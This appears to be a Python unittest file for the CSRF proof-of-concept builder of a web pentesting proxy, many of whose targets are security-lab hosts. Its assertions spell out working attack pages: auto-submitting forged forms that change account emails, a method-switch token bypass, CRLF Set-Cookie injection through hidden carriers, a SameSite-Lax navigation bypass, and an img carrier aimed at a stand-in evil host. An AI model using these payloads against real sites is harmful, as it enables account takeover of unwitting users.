"""Options ▸ CSRFer — the Cross-Site Request Forgery PoC builder. The pure
`csrf_poc_html` builder is checked for: GET params → the form's inputs with no
query on the action; POST body → hidden inputs with the query kept on the action;
the enctype attribute (POST only); the auto-submit script vs. a manual Submit
button; attribute escaping incl. multi-line values; and the URL-decode option.
A headless smoke test builds the dialog and runs Generate / Save."""
import os
import re
import tempfile
import time
import unittest

from _bootstrap import mitmagick as R
from _tk import root as _tk_root, settle

_root = _tk_root()


class Builder(unittest.TestCase):
    def test_post_body_becomes_hidden_inputs(self):
        html = R.csrf_poc_html(
            'POST', 'https://target/graphql',
            body_pairs=[('operationName', 'changeEmail'),
                        ('variables', '{"x":1}')])
        self.assertIn('<form action="https://target/graphql" method="POST"', html)
        self.assertIn('<input type="hidden" name="operationName" '
                      'value="changeEmail" />', html)
        self.assertIn('name="variables" value="{&quot;x&quot;:1}"', html)

    def test_post_keeps_query_on_action(self):
        html = R.csrf_poc_html(
            'POST', 'https://target/api', query_pairs=[('id', '7'), ('a', 'b c')],
            body_pairs=[('email', 'x@y')])
        self.assertIn('action="https://target/api?id=7&amp;a=b+c"', html)
        # body pair is the input, the query pair is NOT an input
        self.assertIn('name="email" value="x@y"', html)
        self.assertNotIn('name="id"', html)

    def test_get_params_become_inputs_and_action_has_no_query(self):
        html = R.csrf_poc_html(
            'GET', 'https://target/search?old=1', query_pairs=[('q', 'hi')],
            body_pairs=[('email', 'x@y')])
        # GET form rebuilds the query from its inputs → action carries no '?'
        self.assertIn('action="https://target/search" method="GET"', html)
        self.assertNotIn('?', html.split('method="GET"')[0])
        # merged: the action's own old=1 and the typed q=hi are both inputs
        self.assertIn('name="old" value="1"', html)
        self.assertIn('name="q" value="hi"', html)
        # a POST-turned-GET carries its former BODY param as a GET input too
        # (the method-based anti-CSRF bypass)
        self.assertIn('name="email" value="x@y"', html)
        # GET form never carries an enctype attribute
        self.assertNotIn('enctype', html)

    def test_get_method_bypass_body_becomes_input(self):
        # POST → GET (token validation depends on method): the body param must
        # appear as a hidden input in the GET form, matching the PortSwigger PoC.
        html = R.csrf_poc_html(
            'GET', 'https://lab.net/my-account/change-email',
            body_pairs=[('email', 'anything@web-security-academy.net')])
        self.assertIn('action="https://lab.net/my-account/change-email"', html)
        self.assertIn('name="email" '
                      'value="anything@web-security-academy.net"', html)
        self.assertIn('document.forms[0].submit();', html)

    def test_enctype_emitted_for_post_only(self):
        post = R.csrf_poc_html('POST', 'https://t/', enctype='text/plain')
        self.assertIn('enctype="text/plain"', post)
        get = R.csrf_poc_html('GET', 'https://t/', enctype='text/plain')
        self.assertNotIn('enctype', get)

    def test_any_content_type_is_emitted_verbatim(self):
        html = R.csrf_poc_html('POST', 'https://t/', enctype='application/json')
        self.assertIn('enctype="application/json"', html)

    def test_auto_submit_script(self):
        html = R.csrf_poc_html('POST', 'https://t/', auto_submit=True)
        self.assertIn('document.forms[0].submit();', html)
        self.assertIn("history.pushState('', '', '/');", html)
        self.assertNotIn('type="submit"', html)

    def test_manual_submit_button(self):
        html = R.csrf_poc_html('POST', 'https://t/', auto_submit=False)
        self.assertIn('<input type="submit" value="Submit request" />', html)
        self.assertNotIn('document.forms[0].submit', html)

    def test_inject_url_img_placed_before_the_form(self):
        # the cookie-injection carrier is emitted BEFORE the <form>, and a PARTIAL
        # inject_url is concatenated onto the target's root origin.
        html = R.csrf_poc_html(
            'POST', 'https://lab.net/my-account/change-email',
            body_pairs=[('email', 'evil@evil.com'), ('csrf', 'TOK')],
            inject_url='/?search=test%0d%0aSet-Cookie:%20csrfKey=KEY%3b%20'
                       'SameSite=None',
            inject_type='img')
        self.assertIn('<img src="https://lab.net/?search=test'
                      '%0d%0aSet-Cookie:%20csrfKey=KEY%3b%20SameSite=None" '
                      'onerror="document.forms[0].submit()">', html)
        self.assertLess(html.index('<img'), html.index('<form'))
        # the plain auto-submit script is still emitted after the form
        self.assertIn("history.pushState('', '', '/');", html)

    def test_inject_cookie_mounts_crlf_set_cookie_line(self):
        # The user gives the endpoint mount + the cookie; the tool assembles the
        # CRLF Set-Cookie;SameSite=None line onto the root origin.
        html = R.csrf_poc_html(
            'POST', 'http://test.com/account',
            body_pairs=[('email', 'evil@evil.com')],
            inject_url='/test/?search=test', inject_cookie='csrf=fake',
            inject_type='img')
        self.assertIn('<img src="http://test.com/test/?search=test'
                      '%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None" '
                      'onerror="document.forms[0].submit()">', html)
        self.assertLess(html.index('<img'), html.index('<form'))

    def test_inject_cookie_blank_uses_url_verbatim(self):
        # With no cookie, the Cookie-inject URL is used as the user wrote it.
        html = R.csrf_poc_html(
            'POST', 'https://lab.net/x',
            inject_url='/?q=a%0d%0aSet-Cookie:%20k=v%3b%20SameSite=None')
        self.assertIn('<img src="https://lab.net/?q=a'
                      '%0d%0aSet-Cookie:%20k=v%3b%20SameSite=None"', html)
        self.assertNotIn('SameSite=None%3b', html)   # no double Set-Cookie mounted

    def test_mode_document_location_top_level_nav(self):
        # The SameSite-Lax bypass: a <script> document.location GET with every param
        # in the query string (the _method override is a param the operator adds).
        html = R.csrf_poc_html(
            'POST', 'https://lab.net/my-account/change-email',
            body_pairs=[('email', 'pwned@web-security-academy.net'),
                        ('_method', 'POST')],
            mode='document.location')
        self.assertIn('document.location = "https://lab.net/my-account/change-email'
                      '?email=pwned@web-security-academy.net&_method=POST";', html)
        self.assertNotIn('<form', html)

    def test_mode_window_open(self):
        html = R.csrf_poc_html('POST', 'https://lab.net/x',
                               body_pairs=[('a', '1')], mode='window.open')
        self.assertIn('window.open("https://lab.net/x?a=1");', html)
        self.assertNotIn('<form', html)

    def test_mode_anchor_link(self):
        html = R.csrf_poc_html('POST', 'https://lab.net/x',
                               body_pairs=[('a', '1')], mode='Anchor link')
        self.assertIn('<a href="https://lab.net/x?a=1">', html)
        self.assertNotIn('<form', html)
        self.assertNotIn('<script', html)

    def test_no_referrer_meta(self):
        html = R.csrf_poc_html('POST', 'https://t/x', body_pairs=[('a', '1')],
                               no_referrer=True)
        self.assertIn('<meta name="referrer" content="no-referrer">', html)
        self.assertLess(html.index('<meta'), html.index('<body>'))
        # off (default) adds no meta
        self.assertNotIn('<meta',
                         R.csrf_poc_html('POST', 'https://t/x',
                                         body_pairs=[('a', '1')]))

    def test_no_referrer_in_navigation_mode(self):
        html = R.csrf_poc_html('POST', 'https://t/x', body_pairs=[('a', '1')],
                               mode='document.location', no_referrer=True)
        self.assertIn('<meta name="referrer" content="no-referrer">', html)

    def test_mode_form_is_the_default(self):
        default = R.csrf_poc_html('POST', 'https://lab.net/x',
                                  body_pairs=[('a', '1')])
        explicit = R.csrf_poc_html('POST', 'https://lab.net/x',
                                   body_pairs=[('a', '1')], mode='Input form')
        self.assertEqual(default, explicit)
        self.assertIn('<form', default)

    def test_nav_mode_escapes_js_string(self):
        html = R.csrf_poc_html('GET', 'https://lab.net/x',
                               query_pairs=[('q', 'a"b')], mode='document.location')
        self.assertNotIn('a"b";', html)          # the quote is escaped in the JS string
        self.assertIn('a\\"b', html)

    def test_inject_url_absolute_used_as_is(self):
        html = R.csrf_poc_html(
            'POST', 'https://lab.net/x', inject_url='https://evil/r?c=X',
            inject_type='img')
        self.assertIn('<img src="https://evil/r?c=X" '
                      'onerror="document.forms[0].submit()">', html)

    def test_inject_type_carriers(self):
        for itype, needle in (
                ('iframe', '<iframe src="https://lab.net/?x" '
                           'onload="document.forms[0].submit()" '
                           'style="display:none"></iframe>'),
                ('script', '<script src="https://lab.net/?x" '
                           'onerror="document.forms[0].submit()"></script>'),
                ('link', '<link rel="stylesheet" href="https://lab.net/?x" '
                         'onerror="document.forms[0].submit()">')):
            html = R.csrf_poc_html('POST', 'https://lab.net/go',
                                   inject_url='/?x', inject_type=itype)
            self.assertIn(needle, html)
            self.assertLess(html.index('<' + itype), html.index('<form'))

    def test_no_inject_url_means_plain_form(self):
        html = R.csrf_poc_html('POST', 'https://lab.net/x',
                               body_pairs=[('a', '1')])
        self.assertNotIn('<img', html)
        self.assertNotIn('<iframe', html)

    def test_multiline_value_kept_on_one_attribute(self):
        html = R.csrf_poc_html(
            'POST', 'https://t/', body_pairs=[('query', '\n  mutation {\n')])
        self.assertIn('name="query" value="&#10;  mutation {&#10;"', html)
        # the value must not break the attribute across physical lines
        line = [ln for ln in html.splitlines() if 'name="query"' in ln][0]
        self.assertTrue(line.strip().endswith('/>'))

    def test_attribute_escaping(self):
        html = R.csrf_poc_html(
            'POST', 'https://t/', body_pairs=[('k', '<a href="x">&')])
        self.assertIn('value="&lt;a href=&quot;x&quot;&gt;&amp;"', html)

    def test_decode_values_urldecodes_first(self):
        # a body pasted already-encoded (Repeater style) decodes to raw values
        html = R.csrf_poc_html(
            'POST', 'https://t/', body_pairs=[('variables', '%7B%22a%22%3A1%7D')],
            decode_values=True)
        self.assertIn('name="variables" value="{&quot;a&quot;:1}"', html)

    def test_encode_values_percent_encodes_body_as_one_blob(self):
        # The whole body is encoded as a single blob, '&' and '=' included — so a
        # value that holds '&' survives as %26 instead of splitting into a new field.
        html = R.csrf_poc_html('POST', 'https://t/',
                               body_pairs=[('comment', 'hi&bye'),
                                           ('email', 'a@b.com')],
                               encode_values=True)
        self.assertIn('name="comment%3Dhi%26bye%26email%3Da%40b.com" value=""', html)
        # off (default) keeps the raw per-field values
        plain = R.csrf_poc_html('POST', 'https://t/',
                                body_pairs=[('email', 'a@b.com')])
        self.assertIn('name="email" value="a@b.com"', plain)

    def test_encode_values_query_stays_structured(self):
        # The query is encoded per name/value (its &/= stay literal as URL separators).
        html = R.csrf_poc_html('GET', 'https://t/',
                               query_pairs=[('a', 'x y'), ('b', '2')],
                               encode_values=True)
        self.assertIn('name="a" value="x%20y"', html)
        self.assertIn('name="b" value="2"', html)

    def test_method_defaults_to_get(self):
        html = R.csrf_poc_html('PUT', 'https://t/')
        self.assertIn('method="GET"', html)

    def test_well_formed_skeleton(self):
        html = R.csrf_poc_html('POST', 'https://t/', body_pairs=[('a', 'b')])
        self.assertTrue(html.startswith('<html>'))
        self.assertIn('<body>', html)
        self.assertEqual(html.count('<form'), 1)
        self.assertEqual(html.count('</form>'), 1)


class Seed(unittest.TestCase):
    """csrf_seed_from_node — derive CSRFer's fields from a captured request."""

    def _node(self, **kw):
        n = R.SiteNode(kw.pop('url', 'https://t/'))
        for k, v in kw.items():
            setattr(n, k, v)
        return n

    def test_none_node_is_empty_defaults(self):
        seed = R.csrf_seed_from_node(None)
        self.assertEqual(seed['url'], '')
        self.assertEqual(seed['ctype'], R.CSRF_FORM_ENCTYPES[0])

    def test_post_form_body_and_query_split_out(self):
        n = self._node(req_method='POST',
                       req_url='https://vuln/email/change?ref=1',
                       req_headers={'Content-Type':
                                    'application/x-www-form-urlencoded'},
                       req_body='email=pwned@evil-user.net')
        seed = R.csrf_seed_from_node(n)
        self.assertEqual(seed['method'], 'POST')
        # query stripped off the target URL and moved to the query box
        self.assertEqual(seed['url'], 'https://vuln/email/change')
        self.assertEqual(seed['query'], 'ref=1')
        self.assertEqual(seed['body'], 'email=pwned@evil-user.net')
        self.assertEqual(seed['ctype'], 'application/x-www-form-urlencoded')

    def test_get_request_infers_method_and_fills_query(self):
        n = self._node(req_method='GET',
                       req_url='https://t/search?q=hi&p=2')
        seed = R.csrf_seed_from_node(n)
        self.assertEqual(seed['method'], 'GET')
        # query kept as the real one-line wire form, not broken across lines
        self.assertEqual(seed['query'], 'q=hi&p=2')
        self.assertEqual(seed['body'], '')

    def test_body_with_two_params_stays_one_line(self):
        n = self._node(req_method='POST', req_url='https://t/change',
                       req_headers={'Content-Type':
                                    'application/x-www-form-urlencoded'},
                       req_body='email=a@b.com&role=admin')
        seed = R.csrf_seed_from_node(n)
        # exactly how the request carried it — one line with &, no line breaks
        self.assertEqual(seed['body'], 'email=a@b.com&role=admin')
        self.assertNotIn('\n', seed['body'])

    def test_json_body_passes_through_verbatim_with_ctype(self):
        n = self._node(req_method='POST', req_url='https://t/api',
                       req_headers={'content-type': 'application/json'},
                       req_body='{"email":"x@y"}')
        seed = R.csrf_seed_from_node(n)
        # not form-shaped → kept verbatim; JSON maps to the text/plain trick
        self.assertEqual(seed['body'], '{"email":"x@y"}')
        self.assertEqual(seed['ctype'], 'text/plain')

    def test_percent_encoded_body_turns_on_decode(self):
        n = self._node(req_method='POST', req_url='https://t/change',
                       req_headers={'Content-Type':
                                    'application/x-www-form-urlencoded'},
                       req_body='email=test%40test.com')
        seed = R.csrf_seed_from_node(n)
        self.assertTrue(seed['decode'])
        # the box still shows the exact wire form; decoding happens at Generate
        self.assertEqual(seed['body'], 'email=test%40test.com')

    def test_plain_values_leave_decode_off(self):
        n = self._node(req_method='POST', req_url='https://t/change',
                       req_body='email=test@test.com')
        self.assertFalse(R.csrf_seed_from_node(n)['decode'])

    def test_csrf_fields_in_body_finds_token_names(self):
        self.assertEqual(
            R.csrf_fields_in_body('email=x@y&csrf=AA&authenticity_token=BB'),
            ['csrf', 'authenticity_token'])
        # one per line too, and a non-token field is ignored
        self.assertEqual(R.csrf_fields_in_body('q=hi\ncsrf_token=ZZ'),
                         ['csrf_token'])
        self.assertEqual(R.csrf_fields_in_body('a=1&b=2'), [])

    def test_csrf_cookie_from_header_finds_any_csrf_name(self):
        self.assertEqual(
            R.csrf_cookie_from_header('session=SESS; csrfKey=KEY123; foo=bar'),
            ('csrfKey', 'KEY123'))
        # any csrf-ish cookie name, not just csrfKey
        self.assertEqual(R.csrf_cookie_from_header('XSRF-TOKEN=abc'),
                         ('XSRF-TOKEN', 'abc'))
        self.assertEqual(R.csrf_cookie_from_header('session=only'), ('', ''))

    def test_method_inferred_from_body_when_unknown(self):
        self.assertEqual(
            R.csrf_seed_from_node(self._node(req_body='a=1'))['method'], 'POST')
        self.assertEqual(
            R.csrf_seed_from_node(self._node())['method'], 'GET')


@unittest.skipIf(_root is None, 'no display for Tk')
class Dialog(unittest.TestCase):
    def setUp(self):
        self.dlg = R._CSRFDialog(_root)
        settle()

    def tearDown(self):
        self.dlg.destroy()
        settle()

    def test_generate_fills_output(self):
        self.dlg._method.set('POST')
        self.dlg._sync()
        self.dlg._url.insert(0, 'https://target/graphql')
        self.dlg._body.set_content('operationName=changeEmail\nvariables={"a":1}')
        self.dlg._generate()
        out = self.dlg.out.get('1.0', 'end-1c')
        self.assertIn('action="https://target/graphql" method="POST"', out)
        self.assertIn('name="operationName" value="changeEmail"', out)

    def test_get_moves_body_to_query_and_locks_body(self):
        self.dlg._body.set_content('email=x@y&role=admin')
        self.dlg._method.set('GET')
        self.dlg._sync()
        # GET has no content type on the wire → greyed, and the Body box is locked
        self.assertEqual(str(self.dlg._ctype_menu.cget('state')), 'disabled')
        self.assertEqual(str(self.dlg._body.cget('state')), 'disabled')
        # the Body Payloads moved into the Query Payloads box
        self.assertEqual(self.dlg._query.get('1.0', 'end-1c'),
                         'email=x@y&role=admin')
        self.assertEqual(self.dlg._body.get('1.0', 'end-1c').strip(), '')
        # back to POST re-enables the Body box
        self.dlg._method.set('POST')
        self.dlg._sync()
        self.assertEqual(str(self.dlg._ctype_menu.cget('state')), 'normal')
        self.assertEqual(str(self.dlg._body.cget('state')), 'normal')

    def test_seeded_percent_encoded_poc_decodes_values(self):
        # A captured urlencoded request (email=test%40test.com) must yield the
        # DECODED value in the PoC input — the browser re-encodes on submit, so a
        # raw %40 would double-encode to %2540 and reach the server wrong.
        node = R.SiteNode('https://lab.net/my-account/change-email')
        node.req_method = 'POST'
        node.req_url = 'https://lab.net/my-account/change-email'
        node.req_headers = {'Content-Type': 'application/x-www-form-urlencoded'}
        node.req_body = 'email=test%40test.com'
        dlg = R._CSRFDialog(_root, node)
        settle()
        try:
            self.assertTrue(dlg._decode.get())
            dlg._method.set('GET')
            dlg._sync()
            dlg._generate()
            out = dlg.out.get('1.0', 'end-1c')
            self.assertIn('name="email" value="test@test.com"', out)
            self.assertNotIn('%40', out)
        finally:
            dlg.destroy()
            settle()

    def test_body_box_uses_the_colour_scheme(self):
        self.assertTrue(hasattr(self.dlg._body, '_syn'))

    def _seeded_dialog(self):
        node = R.SiteNode('https://lab.net/my-account/change-email')
        node.req_method = 'POST'
        node.req_url = 'https://lab.net/my-account/change-email'
        node.req_headers = {'Content-Type': 'application/x-www-form-urlencoded',
                            'Cookie': 'session=SESS; csrfKey=KEYabc',
                            'Referer': 'https://lab.net/my-account'}
        node.req_body = 'email=x@y&csrf=PARAM1'
        dlg = R._CSRFDialog(_root, node)
        settle()
        return dlg

    def test_local_tokens_finds_params_and_cookies(self):
        # The already-present tokens are found by the shared heuristics (never a
        # hardcoded name) with no network: a csrf PARAM and a csrfKey COOKIE.
        dlg = self._seeded_dialog()
        try:
            pairs = {(n, v) for _s, n, v in dlg._local_csrf_tokens()}
            self.assertIn(('csrf', 'PARAM1'), pairs)
            self.assertIn(('csrfKey', 'KEYabc'), pairs)
        finally:
            dlg.destroy()
            settle()

    def test_capture_src_prefers_referer(self):
        dlg = self._seeded_dialog()
        try:
            self.assertEqual(dlg._capture_src(), 'https://lab.net/my-account')
        finally:
            dlg.destroy()
            settle()

    def test_opening_capture_popup_lists_local_and_does_not_fetch(self):
        # Opening the popup shows the local tokens and makes NO request and NO
        # mutation — the fetch only happens on the Capture button.
        dlg = self._seeded_dialog()
        orig = R.helper._fetch_csrf_material

        def boom(*a, **k):
            raise AssertionError('opening must not fetch')
        R.helper._fetch_csrf_material = staticmethod(boom)
        try:
            dlg._open_capture_tokens()
            settle()
            pop = next(w for w in _root.winfo_children()
                       if isinstance(w, R._CSRFCaptureDialog))
            txt = pop._txt.get('1.0', 'end-1c')
            self.assertIn('PARAM1', txt)      # local form param
            self.assertIn('KEYabc', txt)      # local request cookie
            # URL prefilled from the captured Referer, form left untouched
            self.assertEqual(pop._url.get(), 'https://lab.net/my-account')
            self.assertEqual(dlg._body.get('1.0', 'end-1c'), 'email=x@y&csrf=PARAM1')
            pop.destroy()
            settle()
        finally:
            R.helper._fetch_csrf_material = orig
            dlg.destroy()
            settle()

    def test_captured_appends_fresh_tokens(self):
        dlg = self._seeded_dialog()
        try:
            dlg._open_capture_tokens()
            settle()
            pop = next(w for w in _root.winfo_children()
                       if isinstance(w, R._CSRFCaptureDialog))
            # simulate the Capture request landing with fresh material
            pop._captured(({'csrf': 'FRESHPARAM'}, {'csrfKey': 'FRESHKEY'}, None))
            txt = pop._txt.get('1.0', 'end-1c')
            self.assertIn('FRESHPARAM', txt)
            self.assertIn('FRESHKEY', txt)
            pop.destroy()
            settle()
        finally:
            dlg.destroy()
            settle()

    def test_captured_surfaces_fetch_error_in_a_popup(self):
        dlg = self._seeded_dialog()
        warned = {}
        orig_warn = R.warn_unavailable
        R.warn_unavailable = lambda parent, title, msg: warned.update(
            title=title, msg=msg)
        try:
            dlg._open_capture_tokens()
            settle()
            pop = next(w for w in _root.winfo_children()
                       if isinstance(w, R._CSRFCaptureDialog))
            pop._captured((None, None, 'ConnectionError: refused'))
            self.assertEqual(warned.get('title'), 'Capture CSRF tokens')
            self.assertIn('ConnectionError: refused', warned.get('msg', ''))
            pop.destroy()
            settle()
        finally:
            R.warn_unavailable = orig_warn
            dlg.destroy()
            settle()

    def test_capture_requests_token_page_with_session_cookie(self):
        # The Capture button GETs the given URL with the captured session's Cookie.
        dlg = self._seeded_dialog()
        calls = {}

        def fake(src, fields, headers=None, timeout=15.0):
            calls['src'] = src
            calls['cookie'] = (headers or {}).get('Cookie')
            return {'csrf': 'FRESH'}, {}, None
        orig = R.helper._fetch_csrf_material
        R.helper._fetch_csrf_material = staticmethod(fake)
        try:
            dlg._open_capture_tokens()
            settle()
            pop = next(w for w in _root.winfo_children()
                       if isinstance(w, R._CSRFCaptureDialog))
            pop._capture()                      # spawns the worker thread
            for _ in range(100):                # drive the Tk loop + inbox
                _root.update()                  # full update fires the after() drain
                # the button text flips back to 'Capture' once _captured runs
                if 'src' in calls and pop._btn.cget('text').strip() == 'Capture':
                    break
                time.sleep(0.02)
            self.assertEqual(calls.get('src'), 'https://lab.net/my-account')
            self.assertEqual(calls.get('cookie'), 'session=SESS; csrfKey=KEYabc')
            self.assertIn('FRESH', pop._txt.get('1.0', 'end-1c'))
            pop.destroy()
            settle()
        finally:
            R.helper._fetch_csrf_material = orig
            dlg.destroy()
            settle()

    def test_get_dialog_poc_has_body_params_as_inputs(self):
        self.dlg._url.insert(0, 'https://lab.net/my-account/change-email')
        self.dlg._body.set_content('email=anything@web-security-academy.net')
        self.dlg._method.set('GET')
        self.dlg._sync()
        self.dlg._generate()
        out = self.dlg.out.get('1.0', 'end-1c')
        self.assertIn('method="GET"', out)
        self.assertIn('name="email" '
                      'value="anything@web-security-academy.net"', out)

    def test_mode_dropdown_defaults_to_input_form(self):
        self.assertEqual(self.dlg._mode.get(), 'Input form')
        self.assertEqual(list(self.dlg._mode_menu._dd_options),
                         list(R.CSRF_POC_MODES))

    def test_mode_dropdown_width_is_fixed_across_selections(self):
        # The button must NOT resize when a longer value (document.location) is
        # picked — its width is pinned to the widest option.
        widths = set()
        for m in R.CSRF_POC_MODES:
            self.dlg._mode.set(m)
            settle()
            self.dlg._mode_menu.update_idletasks()
            widths.add(self.dlg._mode_menu.winfo_reqwidth())
        self.assertEqual(len(widths), 1, 'mode dropdown resized: %r' % widths)

    def test_dialog_document_location_mode_builds_nav_poc(self):
        self.dlg._url.insert(0, 'https://lab.net/my-account/change-email')
        self.dlg._body.set_content('email=pwned@web-security-academy.net&_method=POST')
        self.dlg._mode.set('document.location')
        self.dlg._sync()
        self.dlg._generate()
        out = self.dlg.out.get('1.0', 'end-1c')
        self.assertIn('document.location = "https://lab.net/my-account/change-email'
                      '?email=pwned@web-security-academy.net&_method=POST";', out)
        self.assertNotIn('<form', out)
        # Content-Type is greyed in a navigation mode (no form on the wire)
        self.assertEqual(str(self.dlg._ctype_menu.cget('state')), 'disabled')

    def test_ctype_is_a_restricted_dropdown_showing_the_value(self):
        # The Content-Type is a dropdown bound to a StringVar, limited to the
        # three form enctypes — no free-typed values — and its button shows the
        # current value as its label.
        self.assertEqual(list(self.dlg._ctype_menu._dd_options),
                         list(R.CSRF_FORM_ENCTYPES))
        self.dlg._set_ctype('text/plain')
        self.assertEqual(self.dlg._ctype.get(), 'text/plain')
        self.assertIn('text/plain', self.dlg._ctype_menu.cget('text'))

    def test_pairs_parsing(self):
        # a real one-line request body splits on &
        self.assertEqual(
            R._CSRFDialog._pairs('a=1&b=2&lone'),
            [('a', '1'), ('b', '2'), ('lone', '')])
        # newlines still separate pairs too, and both may mix
        self.assertEqual(
            R._CSRFDialog._pairs('a=1\n\nb=x=y\nlone&c=3'),
            [('a', '1'), ('b', 'x=y'), ('lone', ''), ('c', '3')])

    def test_send_seeds_fields_but_does_not_auto_generate(self):
        # Send to CSRFer seeds every field, but does NOT build the PoC — the
        # operator reviews the fields and clicks Generate.
        node = R.SiteNode('https://vulnerable-website.com/email/change')
        node.req_method = 'POST'
        node.req_url = 'https://vulnerable-website.com/email/change'
        node.req_headers = {'Content-Type': 'application/x-www-form-urlencoded'}
        node.req_body = 'email=pwned@evil-user.net&role=admin'
        dlg = R._CSRFDialog(_root, node)
        settle()
        try:
            self.assertEqual(dlg._method.get(), 'POST')
            self.assertEqual(dlg._url.get(),
                             'https://vulnerable-website.com/email/change')
            # body shown exactly as the wire request: one line with &
            self.assertEqual(dlg._body.get('1.0', 'end-1c'),
                             'email=pwned@evil-user.net&role=admin')
            # the output stays empty until Generate is clicked
            self.assertEqual(dlg.out.get('1.0', 'end-1c').strip(), '')
            dlg._generate()
            out = dlg.out.get('1.0', 'end-1c')
            self.assertIn('name="email" value="pwned@evil-user.net"', out)
            self.assertIn('name="role" value="admin"', out)
            self.assertIn('document.forms[0].submit();', out)
        finally:
            dlg.destroy()
            settle()

    def test_output_uses_the_colour_scheme(self):
        # The generated HTML PoC is syntax-coloured (ZAP-style colour scheme),
        # like the other request/response boxes.
        self.assertTrue(hasattr(self.dlg.out, '_syn'))
        self.dlg._url.insert(0, 'https://t/')
        self.dlg._body.set_content('email=x@y')
        self.dlg._generate()
        R._syn_paint(self.dlg.out)          # force the debounced repaint now
        syn = [t for t in self.dlg.out.tag_names() if t.startswith('syn_')]
        self.assertTrue(any(self.dlg.out.tag_ranges(t) for t in syn),
                        'no syntax-colour ranges painted on the output')

    def _ordered_labels(self):
        return [t for t, _c in R.standard_menu_order(self.dlg._options_items())]

    def _section(self, name):
        D = R.divider
        ls = self._ordered_labels()
        i = ls.index(D(name))
        rows = []
        for t in ls[i + 1:]:
            if t == R.MENU_END_SECTION or t.startswith('—'):
                break
            rows.append(t)
        return rows

    def test_options_menu_has_view_search_tools_manage_sections(self):
        D = R.divider
        ls = self._ordered_labels()
        for sec in ('Manage', 'Search', 'Tools', 'View'):
            self.assertIn(D(sec), ls)

    def test_options_menu_uses_the_standard_order(self):
        # Same rule as every other Options ▾ (test_options_order): sections
        # alphabetical, and each section's rows ordered by (type, name) — plain
        # options first, then checkboxes — folding case and ignoring marks.
        out = R.standard_menu_order(self.dlg._options_items())
        sec_names, cur, rows = [], None, {}
        for text, cmd in out:
            if cmd is None and text == R.MENU_END_SECTION:
                cur = None
            elif cmd is None and text.startswith('—'):
                cur = R._opt_section_name(text)
                sec_names.append(cur)
                rows[cur] = []
            elif cur is not None:
                rows[cur].append(text)
        self.assertEqual(sec_names, sorted(sec_names,
                                           key=lambda s: R._opt_sort_key(s)))
        for sec, texts in rows.items():
            keys = [(R._opt_row_kind(t), R._opt_sort_key(t)) for t in texts]
            self.assertEqual(keys, sorted(keys), sec)

    def test_manage_section_holds_the_toggles(self):
        raw = self._section('Manage')
        toggles = [t[2:] for t in raw if t[:1] in ('☑', '☐')]
        self.assertIn('Auto-submit on load', toggles)
        self.assertIn('URL-Decode body', toggles)
        self.assertIn('URL-Encode Payloads', toggles)
        self.assertIn('No referrer', toggles)
        # the capture action is a plain row (no mark); auto-apply is gone
        self.assertIn('Capture CSRF tokens…', raw)
        self.assertNotIn('Capture fresh CSRF token', toggles)
        self.assertNotIn('Cookie injection…', raw)

    def test_no_referrer_toggle_adds_meta(self):
        self.assertFalse(self.dlg._no_referrer.get())
        self.dlg._url.insert(0, 'https://t/')
        self.dlg._generate()
        self.assertNotIn('<meta', self.dlg.out.get('1.0', 'end-1c'))
        self.dlg._toggle('noref')         # No referrer on
        out = self.dlg.out.get('1.0', 'end-1c')
        self.assertIn('<meta name="referrer" content="no-referrer">', out)

    def test_url_encode_payloads_blobs_the_body_including_ampersand(self):
        self.assertFalse(self.dlg._encode.get())
        self.dlg._url.insert(0, 'https://t/')
        # a value that itself contains '&' — off, it splits into a second field
        self.dlg._body.set_content('comment=hi&bye')
        self.dlg._generate()
        off = self.dlg.out.get('1.0', 'end-1c')
        self.assertIn('name="comment" value="hi"', off)
        self.dlg._toggle('encode')        # URL-Encode Payloads on
        out = self.dlg.out.get('1.0', 'end-1c')
        # the whole body is one encoded blob; the '&' is now %26, not a separator
        self.assertIn('name="comment%3Dhi%26bye" value=""', out)

    def _labels(self):
        def walk(w):
            yield w
            for c in w.winfo_children():
                yield from walk(c)
        return [w for w in walk(self.dlg) if w.winfo_class() == 'Label']

    def test_no_title_label_and_options_shares_target_url_row(self):
        # The old 'CSRFer' title label is gone, and Options ▾ sits on the same
        # line as the 'Target URL:' label (same parent frame), not its own row.
        labels = self._labels()
        texts = [w.cget('text') for w in labels]
        self.assertNotIn('CSRFer', texts)
        url_lbl = next(w for w in labels if w.cget('text') == 'Target URL:')
        self.assertEqual(self.dlg._opt_btn.winfo_parent(),
                         url_lbl.winfo_parent())

    def test_checkboxes_removed_from_the_dialog_body(self):
        # the toggles live only in Options ▾ ▸ Manage now — no Checkbutton widget
        def walk(w):
            out = [w]
            for c in w.winfo_children():
                out += walk(c)
            return out
        checks = [w for w in walk(self.dlg)
                  if w.winfo_class() == 'Checkbutton']
        self.assertEqual(checks, [])

    def test_view_section_word_wrap_and_reset(self):
        view = self._section('View')
        self.assertIn('Reset view', view)
        self.assertTrue(any('Word wrap' in t for t in view))
        self.assertEqual(str(self.dlg.out.cget('wrap')), 'none')
        self.dlg._toggle_wrap()
        self.assertEqual(str(self.dlg.out.cget('wrap')), 'word')
        self.dlg._reset_view()
        self.assertEqual(str(self.dlg.out.cget('wrap')), 'none')

    def test_manage_toggle_regenerates_output(self):
        self.dlg._url.insert(0, 'https://t/')
        self.dlg._generate()
        self.assertIn('document.forms[0].submit();',
                      self.dlg.out.get('1.0', 'end-1c'))
        self.dlg._toggle('auto')          # turn Auto-submit off
        out = self.dlg.out.get('1.0', 'end-1c')
        self.assertNotIn('document.forms[0].submit();', out)
        self.assertIn('type="submit"', out)

    def test_save_writes_file(self):
        self.dlg._url.insert(0, 'https://t/')
        self.dlg._generate()
        html = self.dlg.out.get('1.0', 'end-1c')
        fd, path = tempfile.mkstemp(suffix='.html')
        os.close(fd)
        try:
            with open(path, 'w', encoding='utf-8') as fh:
                fh.write(html)
            with open(path, encoding='utf-8') as fh:
                self.assertIn('<form', fh.read())
        finally:
            os.remove(path)


if __name__ == '__main__':
    unittest.main()
